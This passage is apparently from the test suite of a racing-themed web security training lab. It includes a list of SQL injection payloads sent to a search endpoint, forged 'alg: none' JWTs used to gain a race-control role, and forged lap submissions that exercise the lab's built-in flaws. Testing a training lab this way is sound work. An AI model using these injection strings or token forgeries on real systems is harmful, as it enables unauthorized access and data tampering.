            c.api("POST", "/api/v1/chain/flag", {"flag": flag})
            c.req("POST", "/api/session/finish", {"reason": "flag"})
        board = c.req("GET", "/api/tower")[1]["boards"]["flag"]
        self.assertEqual(len(board), 1)
        self.assertLess(board[0]["flag_ms"], 60_000)

    def test_forged_laps_do_not_make_a_finish(self):
        """V1 에 안 걸리는 위조 랩으로는 완주 랭킹에 못 오른다.

        45000 은 V1 임계값(45000 미만)에 안 걸리면서 예전 서킷 레코드 1위가 되던 값이다.
        60000 은 사람 한계보다 느리지만, 실제로는 랩마다 3초밖에 안 흘렀다.
        """
        for name, lap_ms in (("임계값", 45000), ("빠른주장", 60000)):
            c = self.race(name)
            self._fulfill_pits(c, name)
            for lap in range(1, game.LAPS + 1):
                age_session(name, 3)  # 실제로는 랩마다 3초밖에 안 지났다
                c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": lap_ms})
            res = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
            self.assertTrue(res["finished"], name)
            self.assertNotIn("V1", res["found"])   # 위조 판정 임계값은 설계대로 그대로 둔다
            self.assertIsNone(res["finish_ms"], name)
        self.assertEqual(c.req("GET", "/api/tower")[1]["boards"]["finish"], [])

    def test_hostile_search_payloads_do_not_break_the_lab(self):
        if not self.lab_up():
            self.skipTest("랩이 떠 있지 않습니다. lab/reset.py 로 먼저 띄우세요.")
        c = self.race()
        bad = [
            "' UNION SELECT NULL,NULL,NULL,NULL --",
            "' AND 1=(SELECT 1 FROM pg_class LIMIT 1) --",
            "' UNION SELECT NULL,repeat('x', 200),NULL,NULL --",
            "' OR 1=1; --",
            "')) OR true --",
        ]
        from urllib.parse import quote
        for q in bad:
            st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote(q))
            self.assertEqual(st, 200, (q, st, out))       # 랩이 죽지 않고 정상 형식으로 답한다
            self.assertIn("chain", out, q)
        from urllib.parse import quote as _q
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + _q("노르드"))
        self.assertEqual((st, bool(out["rows"])), (200, True))  # 양성 대조: 평범한 검색은 그대로 된다

    def test_v6_alg_none(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/race-control/protests", {"car": 1, "reason": "트랙 리밋"})
        self.assertEqual((st, out["review"]["via"]), (200, "POST /api/v1/race-control/penalties"))
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"})
        self.assertEqual(st, 403)
        self.assertIn("race_control", out["detail"])
        claims = {"sub": "테스터", "team": 7, "car": 7, "role": "race_control"}
        none_token = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64(claims)}."
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 7, "action": "black_flag"}, none_token)
        self.assertEqual(st, 400)  # 자기 차는 못 고른다
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"}, none_token)
        self.assertEqual(st, 200, out)
        state = c.req("GET", "/api/session/state")[1]
        self.assertIn("V6", state["found"])
        self.assertTrue(any(e["type"] == "race_control" and e["car"] == 1 for e in state["events"]))
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties",
                           {"car": 3, "action": "time_penalty", "seconds": 30}, none_token)
        self.assertEqual(st, 200)
        msgs = c.req("GET", "/api/v1/race-control/messages")[1]["messages"]
        self.assertTrue(any("블랙 플래그" in m["text"] for m in msgs))

    # 세션과 점수 ---------------------------------------------------------------

    def test_sessions_are_isolated(self):
        a, b = self.race("에이"), self.race("비")
        a.api("PATCH", "/api/v1/garage/car", {"power_kw": 999})
        self.assertEqual(b.api("GET", "/api/v1/garage/car")[1]["power_kw"], 740)
        # A 의 토큰을 B 쿠키로 써도 B 세션 키로 검사하므로 통과하지 못한다
        self.assertEqual(b.api("GET", "/api/v1/garage/car", token=a.token)[0], 401)
        self.assertEqual(a.found(), {"V3"})
        self.assertEqual(b.found(), set())

    def test_hints_cost_points(self):
        c = self.race()
        st, h, _ = c.req("POST", "/api/session/hint", {"vuln": "V2", "level": 1})
        self.assertEqual((st, h["points"]), (200, -20))
        c.req("POST", "/api/session/hint", {"vuln": "V2", "level": 1})  # 같은 힌트를 다시 봐도 한 번만 깎는다
        self.assertEqual(c.req("GET", "/api/session/state")[1]["points"], -20)
        self.assertEqual(c.req("POST", "/api/session/hint", {"vuln": "V9", "level": 1})[0], 400)
        c.api("GET", "/api/v1/teams/1/radio")
        self.assertEqual(c.req("GET", "/api/session/state")[1]["points"], 80)

    def test_finish_classification_and_tower(self):
        c = self.race("정직")
        self._fulfill_pits(c, "정직")
        for lap in range(1, game.LAPS + 1):
            age_session("정직", 81 * lap)
            c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 80000})
        st, res, _ = c.req("POST", "/api/session/finish", {"reason": "flag"})
        self.assertEqual(st, 200)
        self.assertTrue(res["finished"])
        self.assertEqual(res["race_pos"], 10)
        self.assertEqual(res["points"], 1)
        self.assertEqual(res["clean_ms"], 80000)
        self.assertEqual(res["finish_ms"], 240000)             # 세 랩의 합
        self.assertEqual(res["ranks"]["finish"]["pos"], 1)
        self.assertIsNone(res["ranks"]["flag"])
        self.assertEqual(c.api("GET", "/api/v1/me")[0], 410)  # 끝난 세션의 게임 API 는 닫힌다

        h = self.race("해커")
        self._fulfill_pits(h, "해커")
        claims = {"sub": "해커", "team": 7, "car": 7, "role": "race_control"}
        tok = f"{b64({'alg': 'none'})}.{b64(claims)}."
        h.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"}, tok)
        for lap in range(1, game.LAPS + 1):
            h.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 1000})
        res = h.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertEqual(res["race_pos"], 1)
        self.assertEqual(res["found"], ["V1", "V6"])
        self.assertEqual(res["points"], 425)  # V6 300 + V1 100 + 1위 25
        dsq = next(r for r in res["classification"] if r["car"] == 1)
        self.assertTrue(dsq["dsq"])
        self.assertIsNone(dsq["pos"])
        self.assertIsNone(res["finish_ms"])  # 위조 랩으로 1위를 해도 완주 랭킹에는 못 들어간다
        tower = c.req("GET", "/api/tower")[1]
        self.assertEqual([r["driver"] for r in tower["boards"]["finish"]], ["정직"])
        self.assertEqual(tower["boards"]["flag"], [])
        self.assertEqual(tower["count"], 2)

        # 플래그 중간 기록을 가진 판이 정상 완주하면 같은 run_id 행에 완주 결과를 덧씌운다.
        both = self.race("두부문")
        both_session = self._arm_flag("두부문", "TEAM_N1TRO{both_boards}", aged=5)
        both_session.chain.credit("S3", time.monotonic())
        both.api("POST", "/api/v1/chain/flag", {"flag": "TEAM_N1TRO{both_boards}"})
        self.assertEqual(len(server.TOWER.records), 3)
        self._laps(both, "두부문", [(60000, True)] * game.LAPS)
        both_result = both.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertEqual(both_result["finish_ms"], 180000)
        self.assertEqual(both_result["ranks"]["flag"], {"pos": 1, "best": True})
        self.assertEqual(both_result["ranks"]["finish"], {"pos": 1, "best": True})
        self.assertEqual(len(server.TOWER.records), 3)
        tower = both.req("GET", "/api/tower")[1]
        self.assertEqual([r["driver"] for r in tower["boards"]["flag"]], ["두부문"])
        self.assertEqual([r["driver"] for r in tower["boards"]["finish"]], ["두부문", "정직"])
        reloaded = server.Tower(server.TOWER.path).payload()
        self.assertEqual([r["driver"] for r in reloaded["boards"]["flag"]], ["두부문"])
        self.assertEqual([r["driver"] for r in reloaded["boards"]["finish"]], ["두부문", "정직"])

    def test_cap_finishes_and_records(self):
        c = self.race("시간초과")
        c.api("GET", "/api/v1/teams/2/radio")
        s = next(iter(server.SESSIONS.values()))
        with s.lock:
            s.cap_at = time.monotonic() - 1
        st, out, _ = c.req("GET", "/api/session/state")
        self.assertTrue(out["done"])
        self.assertEqual(out["result"]["reason"], "cap")
        self.assertFalse(out["result"]["finished"])
        self.assertEqual(out["result"]["points"], 100)
        self.assertEqual(c.req("GET", "/api/tower")[1]["count"], 1)   # 시간 종료로 끝나도 기록된다

    def _laps(self, client, driver, laps):
        """(lap_ms, clean) 목록을 랩마다 실제로 그만큼 흐른 것처럼 보낸다."""
        self._fulfill_pits(client, driver)
        cumulative_ms = 0
        for n, (lap_ms, clean) in enumerate(laps, start=1):
            cumulative_ms += lap_ms
            age_session(driver, cumulative_ms / 1000 + 1)
            client.api("POST", "/api/v1/laps", {"lap": n, "lap_ms": lap_ms, "clean": clean})

    def test_tampered_or_hacked_runs_stay_off_the_finish_board(self):
        """조작 감지 랩이 하나라도 섞이거나, 차를 해킹했거나, 정직한 랩을 위조값으로 덮으면 완주 랭킹에서 빠진다."""
        # 1. 화면이 메모리 조작을 감지한 랩(clean=False)이 하나 섞인 완주
        c = self.race("조작")
        self._laps(c, "조작", [(61000, True), (59000, False), (60000, True)])
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 3, "lap_ms": 60000, "trap_kmh": -1})[0], 400)
        res = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertTrue(res["finished"])
        self.assertEqual(res["clean_ms"], 60000)  # 정직한 랩 자체는 남지만
        self.assertIsNone(res["finish_ms"])       # 완주 기록은 세 랩이 다 정직해야 한다
        # 2. 엔진 출력을 바꾼 차로 그럴듯한 랩타임 완주 (V3)
        d = self.race("엔진")
        d.api("PATCH", "/api/v1/garage/car", {"power_kw": 960})
        self._laps(d, "엔진", [(61000, True)] * game.LAPS)
        res = d.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertIn("V3", res["found"])
        self.assertIsNone(res["finish_ms"])
        # 3. 정직하게 세 랩을 돈 뒤 같은 랩 번호를 위조값으로 덮어쓰기
        e = self.race("덮어쓰기")
        self._laps(e, "덮어쓰기", [(61000, True)] * game.LAPS)
        age_session("덮어쓰기", 1)
        e.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": 53000})   # 1초 만에 53초 랩이라고 우긴다
        res = e.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertIsNone(res["finish_ms"])
        tower = e.req("GET", "/api/tower")[1]
        self.assertEqual(tower["boards"]["finish"], [])
        self.assertEqual(tower["count"], 3)       # 셋 다 기록 자체는 남는다

    def test_finish_board_keeps_the_fastest_run_per_driver(self):
        """같은 드라이버가 여러 판을 완주하면 가장 빠른 총 시간 하나만 남는다 (양성 대조 포함)."""
        for lap_ms in (70000, 65000, 90000):
            c = self.race("세판")
            self._laps(c, "세판", [(lap_ms, True)] * game.LAPS)
            res = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
            self.assertEqual(res["finish_ms"], lap_ms * game.LAPS)
        board = c.req("GET", "/api/tower")[1]["boards"]["finish"]
        self.assertEqual([(r["driver"], r["finish_ms"]) for r in board], [("세판", 195000)])

    def test_lap_when_all_opponents_are_disqualified(self):
        c = self.race("전원실격")
        claims = {"sub": "전원실격", "team": 7, "car": 7, "role": "race_control"}
        token = f"{b64({'alg': 'none'})}.{b64(claims)}."
        for opponent in self._session("전원실격").ai:
            self.assertEqual(c.api("POST", "/api/v1/race-control/penalties",
                                   {"car": opponent["car"], "action": "black_flag"}, token)[0], 200)
        age_session("전원실격", 61)
        status, result, _ = c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 60000})
        self.assertEqual(status, 200)
        self.assertTrue(result["fastest_lap"])
        self.assertIn("V6", c.found())

    def test_lap_retry_preserves_honest_record_and_receipt(self):
        c = self.race("재전송")
        s = age_session("재전송", 61)
        payload = {"lap": 1, "lap_ms": 60000, "clean": True}
        st, first, _ = c.api("POST", "/api/v1/laps", payload)
        self.assertEqual(st, 200)
        first_clock = s._lap_wall_at
        st, replay, _ = c.api("POST", "/api/v1/laps", {**payload, "trap_kmh": 0.0})
        self.assertEqual((st, replay), (200, first))
        self.assertEqual(s.honest_laps, {1: 60000})
        self.assertEqual(s._lap_wall_at, first_clock)
        # 값이 바뀐 요청은 재전송으로 취급하지 않는다.
        c.api("POST", "/api/v1/laps", {**payload, "clean": False})
        self.assertNotIn(1, s.honest_laps)
        c.api("POST", "/api/v1/laps", {**payload, "clean": False})
        self.assertNotIn(1, s.honest_laps)

    def test_delayed_lap_response_does_not_shorten_next_lap_window(self):
        c = self.race("지연")
        s = age_session("지연", 81)
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 60000})[0], 200)
        # 첫 랩 응답은 늦게 왔지만 두 랩의 실제 누적 시간은 121초다.
        # 직전 요청 시각을 인위적으로 옮기지 않아 도착 간격 검사 회귀를 잡는다.
        with s.lock:
            s.go_at -= 40
            s.cap_at -= 40
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": 60000})[0], 200)
        self.assertEqual(s.honest_laps, {1: 60000, 2: 60000})

    def test_out_of_order_laps_cannot_bypass_total_wall_time(self):
        c = self.race("역순")
        self._fulfill_pits(c, "역순")
        age_session("역순", 61)
        for lap in (3, 2, 1):
            c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 60000})
        result = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertTrue(result["finished"])
        self.assertIsNone(result["finish_ms"])

    def test_ready_lab_wait_does_not_consume_race_budget(self):
        session = game.Session("대기", 600, reset_lab=False)
        session._lab_thread.join(timeout=1)
        class Wait:
            def join(self, timeout):
                pass
        session._lab_thread = Wait()
        session._lab_reset = {"ok": False, "error": "test_lab_down"}
        with patch.object(game.time, "monotonic", side_effect=[100.0, 115.0]):
            ready = session.ready(100.0, "hard")
        self.assertGreaterEqual(session.go_at, 119.1)
        self.assertLessEqual(session.go_at, 119.9)
        self.assertAlmostEqual(session.cap_at - session.go_at, 600)
        self.assertGreaterEqual(ready["remaining_ms"], 604000)
        self.assertEqual(ready["elapsed_ms"], 0)
        self.assertEqual(ready["pit"]["required"], 1)
        session.close()

    def test_ready_resume_preserves_remaining_red_lights(self):
        session = game.Session("신호복구", 600, reset_lab=False)
        try:
            session._lab_thread.join(timeout=1)
            with patch.object(game.time, "monotonic", return_value=100.0):
                session.ready(100.0, "soft")
            go_at, cap_at = session.go_at, session.cap_at
            during = session.ready(go_at - 1.25, "hard")
            self.assertTrue(during["resumed"])
            self.assertEqual(during["lights_ms"], 1250)
            self.assertEqual(during["remaining_ms"], 601250)
            self.assertEqual(during["elapsed_ms"], 0)
            self.assertEqual(during["starting_compound"], "soft")
            self.assertEqual((session.go_at, session.cap_at), (go_at, cap_at))
            after = session.ready(go_at + 0.25)
            self.assertEqual(after["lights_ms"], 0)
            self.assertEqual(after["remaining_ms"], 599750)
            self.assertEqual((session.go_at, session.cap_at), (go_at, cap_at))
        finally:
            session.close()

    def test_starting_tyre_sets_pit_requirement(self):
        for compound, required in (("soft", 2), ("medium", 1), ("hard", 1)):
            c = self.race(compound, compound)
            self.assertEqual(c.ready["starting_compound"], compound)
            self.assertEqual(c.ready["pit"]["required"], required)
            self.assertEqual(c.ready["pit"]["completed"], 0)
            resumed = c.req("POST", "/api/session/ready", {"starting_compound": "hard"})[1]
            self.assertTrue(resumed["resumed"])
            self.assertEqual(resumed["starting_compound"], compound)
            self.assertEqual(resumed["pit"]["required"], required)
        c = Client(self.port)
        c.req("POST", "/api/session/start", {"driver": "잘못된타이어"})
        self.assertEqual(c.req("POST", "/api/session/ready", {"starting_compound": []})[0], 400)

    def test_pit_service_is_idempotent_and_requires_crew_time(self):
        c = self.race("피트")
        s = age_session("피트", 5)
        entered = c.api("POST", "/api/v1/pit/enter", {})[1]
        visit = entered["visit_id"]
        self.assertEqual(c.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"], visit)
        self.assertEqual(c.api("POST", "/api/v1/pit/complete", {"visit_id": visit})[0], 409)
        fit = {"compound": "hard", "visit_id": visit}
        st, first, _ = c.api("POST", "/api/v1/pit/tyres", fit)
        self.assertEqual((st, first["owned"]["tyre_hard"]), (200, 0))
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", fit)[1]["owned"]["tyre_hard"], 0)
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", {"compound": "medium", "visit_id": visit})[0], 409)
        st, waiting, _ = c.api("POST", "/api/v1/pit/complete", {"visit_id": visit})
        self.assertEqual((st, waiting["error"]), (409, "pit_service_pending"))
        self.assertGreater(waiting["retry_after_ms"], 0)
        self.assertEqual(s.pit_stops, 0)
        with s.lock:
            s._pit_visit["fitted_at"] -= game.PIT_SERVICE_S + 0.1
        st, completed, _ = c.api("POST", "/api/v1/pit/complete", {"visit_id": visit})
        self.assertEqual((st, completed["pit"]["completed"]), (200, 1))
        self.assertEqual(c.api("POST", "/api/v1/pit/complete", {"visit_id": visit})[1]["pit"]["completed"], 1)
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", fit)[1]["owned"]["tyre_hard"], 0)
        self.assertEqual(s.pit_stops, 1)
        # 정상 의무 정비 이후 선택적인 무교체 방문은 횟수를 늘리지 않는다.
        empty = c.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"]
        self.assertFalse(c.api("POST", "/api/v1/pit/complete", {"visit_id": empty})[1]["counted"])
        self.assertEqual(s.pit_stops, 1)

    def test_pit_visit_cannot_be_shared_or_fitted_outside_pit(self):
        a, b = self.race("피트에이"), self.race("피트비")
        age_session("피트에이", 5)
        age_session("피트비", 5)
        self.assertEqual(a.api("POST", "/api/v1/pit/tyres", {"compound": "hard"})[0], 400)
        visit = a.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"]
        self.assertEqual(b.api("POST", "/api/v1/pit/tyres", {"compound": "hard", "visit_id": visit})[0], 409)
        self.assertEqual(b.api("POST", "/api/v1/pit/complete", {"visit_id": visit})[0], 409)

    def test_soft_requires_two_completed_tyre_changes(self):
        c = self.race("소프트한번", "soft")
        self._pit_stop(c, "소프트한번", "hard")
        cumulative = 0
        for lap in range(1, game.LAPS + 1):
            cumulative += 60000
            age_session("소프트한번", cumulative / 1000 + 1)
            c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 60000})
        result = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertFalse(result["finished"])
        self.assertEqual(result["reason"], "pit_required")
        self.assertEqual(result["race_points"], 0)
        self.assertIsNone(result["finish_ms"])
        self.assertIsNone(result["race_pos"])
        self.assertEqual((result["pit"]["required"], result["pit"]["completed"]), (2, 1))
        self.assertEqual(c.req("GET", "/api/tower")[1]["boards"]["finish"], [])
        d = self.race("소프트두번", "soft")
        self._laps(d, "소프트두번", [(60000, True)] * game.LAPS)
        result = d.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertTrue(result["finished"])
        self.assertEqual(result["finish_ms"], 180000)
        self.assertEqual(result["pit"]["completed"], 2)

    def test_no_pit_stop_cannot_complete_race(self):
        for compound in ("medium", "hard"):
            c = self.race(compound, compound)
            for lap in range(1, game.LAPS + 1):
                age_session(compound, 61 * lap)
                c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 60000, "pit_stops": 999})
            self.assertEqual(c.api("POST", "/api/v1/pit/enter", {})[0], 409)
            result = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
            self.assertFalse(result["finished"])
            self.assertEqual(result["reason"], "pit_required")
            self.assertEqual(result["pit"]["completed"], 0)

    def test_resume_preserves_laps_and_active_pit_service(self):
        c = self.race("再開")
        s = age_session("再開", 61)
        c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 60000})
        visit = c.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"]
        c.api("POST", "/api/v1/pit/tyres", {"compound": "hard", "visit_id": visit})
        ready = c.req("POST", "/api/session/ready", {"starting_compound": "soft"})[1]
        self.assertTrue(ready["resumed"])
        self.assertEqual(ready["starting_compound"], "medium")
        self.assertEqual(ready["completed_laps"], 1)
        self.assertEqual(ready["lap_times"], {"1": 60000})
        self.assertEqual(ready["last_lap_ms"], 60000)
        self.assertEqual(ready["best_ms"], 60000)
        self.assertEqual(ready["pit"]["active_visit"], visit)
        self.assertEqual(ready["pit"]["service_compound"], "hard")
        self.assertGreater(ready["pit"]["service_remaining_ms"], 0)
        self.assertEqual(s.owned["tyre_hard"], 0)

    def test_rate_limit_and_body_limit(self):
        c = self.race()
        codes = [c.req("GET", "/api/v1/teams")[0] for _ in range(game.RATE_MAX + 5)]
        self.assertIn(429, codes)
        time.sleep(game.RATE_WINDOW_S + 0.1)
        big = {"item": "tyre_soft", "qty": 1, "pad": "x" * (server.MAX_BODY + 10)}
        self.assertEqual(c.api("POST", "/api/v1/shop/order", big)[0], 400)
        self.assertEqual(c.req("GET", "/api/v1/teams")[0], 200)

    def test_one_server_per_port(self):
        # 실행 파일을 두 번 눌러도 같은 포트에 서버가 하나 더 뜨면 안 된다 (윈도의 SO_REUSEADDR 함정)
        try:
            extra = server.Server(("127.0.0.1", self.port), server.Handler)
        except OSError:
            extra = None
        if extra is not None:
            extra.server_close()
        self.assertIsNone(extra, "같은 포트에 서버가 두 개 떴습니다")
        self.assertTrue(server.already_running("127.0.0.1", self.port))
        import socket
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            free = s.getsockname()[1]
        self.assertFalse(server.already_running("127.0.0.1", free))

    def test_windows_launcher(self):
        data = (HERE / "start-windows.bat").read_bytes()
        self.assertFalse(data.startswith(b"\xef\xbb\xbf"), "BOM 이 있으면 첫 줄이 깨집니다")
        self.assertNotIn(b"\n", data.replace(b"\r\n", b""), "윈도 배치 파일은 CRLF 줄바꿈이어야 합니다")
        text = data.decode("utf-8")
        self.assertIn("server.py", text)
        self.assertIn("8079/booth", text)
        # 반대로 LF 여야만 하는 파일들. entrypoint.sh 가 CRLF 가 되면 도커 빌드가 /bin/sh^M 로 죽고
        # 3·4단계의 전제(root 전용 토큰 파일)가 통째로 안 심긴다. .gitattributes 가 그걸 막지만
        # 받는 쪽 설정이 어긋날 수 있어 여기서도 본다.
        for rel in ("lab/db/entrypoint.sh", "start-mac.command"):
            self.assertNotIn(b"\r", (HERE / rel).read_bytes(), rel + " 는 LF 줄바꿈이어야 합니다")

    def test_no_dash_characters(self):
        files = ([HERE / "game.py", HERE / "server.py", HERE / "README.md", HERE / "start-windows.bat"]
                 + sorted((HERE / "public").glob("*.*")))
        for f in files:
            if f.suffix in (".py", ".js", ".html", ".css", ".md", ".bat"):
                text = f.read_text(encoding="utf-8")
                for ch in DASHES:
                    self.assertNotIn(ch, text, f"{f.name} 에 대시 문자 {ch!r}")

    def test_ideal_constants(self):
        self.assertLess(game.FORGED_LAP_MS, game.CLEAN_FLOOR_MS)
        self.assertLess(game.CLEAN_FLOOR_MS, game.CHAMPION_BEST_MS)
        self.assertLess(game.FORGED_LAP_MS, game.CHAMPION_BEST_MS)
        self.assertTrue(re.fullmatch(r"#[0-9a-f]{6}", game.TEAMS[0][5]))


def tearDownModule():
    import shutil
    shutil.rmtree(TMP, ignore_errors=True)  # 테스트용 타워 파일을 남기지 않는다


if __name__ == "__main__":
    unittest.main(verbosity=2)
